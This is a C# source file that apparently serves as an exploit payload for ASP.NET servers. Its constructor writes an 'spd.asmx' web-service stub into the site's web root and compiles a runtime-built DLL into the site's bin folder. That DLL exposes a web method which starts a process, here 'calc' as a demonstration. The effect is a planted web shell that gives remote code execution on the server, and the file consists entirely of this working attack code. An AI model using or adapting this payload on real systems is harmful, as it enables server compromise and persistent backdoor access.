using System;
using System.CodeDom.Compiler;
using System.Collections.Generic;
using System.IO;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Web;

namespace G
{
    public class G
    {
        public G()
        {
            using (FileStream fs = File.Create(System.Web.HttpContext.Current.Server.MapPath("~") + "spd.asmx"))
            {
                byte[] buffer = new UTF8Encoding(true).GetBytes("<%@ WebService Language=\"C#\" CodeBehind=\"spd.asmx.cs\" Class=\"spd.gWebService\" %>\r\n");
                fs.Write(buffer, 0, buffer.Length);
            }

            List<string> s = new List<string>();
            StringBuilder stringBuilder = new StringBuilder();
            stringBuilder.Append("using System.Web;");
            stringBuilder.Append("\n");
            stringBuilder.Append("using TrySpawnDll;\n");
            stringBuilder.Append("namespace sp");
            stringBuilder.Append("\n");
            stringBuilder.Append("{");
            stringBuilder.Append("\n");
            stringBuilder.Append("[System.Serializable]");
            stringBuilder.Append("\n");
            stringBuilder.Append("public class sp : Class2");
            stringBuilder.Append("{");
            stringBuilder.Append("public sp() { string a = \"Hello World\"; }");
            stringBuilder.Append("\n");
            stringBuilder.Append("}");
            stringBuilder.Append("\n");
            stringBuilder.Append("}");
            stringBuilder.Append("\n");
            s.Add(stringBuilder.ToString());

            StringBuilder stringBuilder1 = new StringBuilder();
            stringBuilder1.Append("using System.Web;\n");
            stringBuilder1.Append("namespace ");
            stringBuilder1.Append("spd\n");
            stringBuilder1.Append("{\n");
            stringBuilder1.Append("[System.Web.Services.WebService(Namespace = \"http://tempuri.org/\")]\n");
            stringBuilder1.Append("[System.Web.Services.WebServiceBinding(ConformsTo = System.Web.Services.WsiProfiles.BasicProfile1_1)]\n");
            stringBuilder1.Append("[System.ComponentModel.ToolboxItem(false)]\n");
            stringBuilder1.Append("public class ");
            stringBuilder1.Append("gWebService");
            stringBuilder1.Append(" : System.Web.Services.WebService\n");
            stringBuilder1.Append("{\n");
            stringBuilder1.Append("[System.Web.Services.WebMethod]\n");
            stringBuilder1.Append("public string gdll()\n");
            stringBuilder1.Append("{\n");
            stringBuilder1.Append("System.Diagnostics.Process.Start(\"calc\");\n");
            stringBuilder1.Append("return \"Hello World\";\n");
            stringBuilder1.Append("}\n");
            stringBuilder1.Append("}\n");
            stringBuilder1.Append("}\n");
            s.Add(stringBuilder1.ToString());


            using (Microsoft.CSharp.CSharpCodeProvider cSharpCodeProvider = new Microsoft.CSharp.CSharpCodeProvider())
            {
                CompilerParameters compilerParameters = new CompilerParameters();
                compilerParameters.GenerateInMemory = true;
                compilerParameters.GenerateExecutable = false;
                compilerParameters.CompilerOptions = "/optimize";
                compilerParameters.IncludeDebugInformation = false;
                compilerParameters.OutputAssembly = System.Web.HttpContext.Current.Server.MapPath("~") + "/bin/TrySpawnDll1.dll";
                HashSet<string> hash = new HashSet<string>();
                List<string> list = new List<string>();
                list.Add(System.Web.HttpContext.Current.Server.MapPath("~") + "/bin");
                list.Add("C:\\Windows\\Microsoft.NET\\assembly\\GAC_64");
                list.Add("C:\\Windows\\Microsoft.NET\\assembly\\GAC_MSIL");
                foreach (string path in list)
                {
                    DirectoryInfo directory = new DirectoryInfo(path);
                    foreach (FileInfo file in directory.GetFiles("*.dll", SearchOption.AllDirectories))
                    {
                        try
                        {
                            AssemblyName assemblyName = AssemblyName.GetAssemblyName(file.FullName);
                            if (assemblyName.Name == "mscorlib")
                            {
                                continue;
                            }
                            if (!hash.Contains(assemblyName.Name))
                            {
                                hash.Add(assemblyName.Name);
                                compilerParameters.ReferencedAssemblies.Add(file.FullName);
                            }
                        }
                        catch { continue; }
                    }
                }
                CompilerResults compilerResults = cSharpCodeProvider.CompileAssemblyFromSource(compilerParameters, s.ToArray());
                if (compilerResults.Errors.HasErrors)
                {
                    StringBuilder stringBuilder2 = new StringBuilder();
                    if (compilerResults.Errors != null)
                    {
                        foreach (object obj in compilerResults.Errors)
                        {
                            CompilerError compilerError = (CompilerError)obj;
                            if (!compilerError.IsWarning)
                            {
                                stringBuilder2.Append(compilerError.ErrorText);
                            }
                        }
                    }
                }
            }
        }
    }
}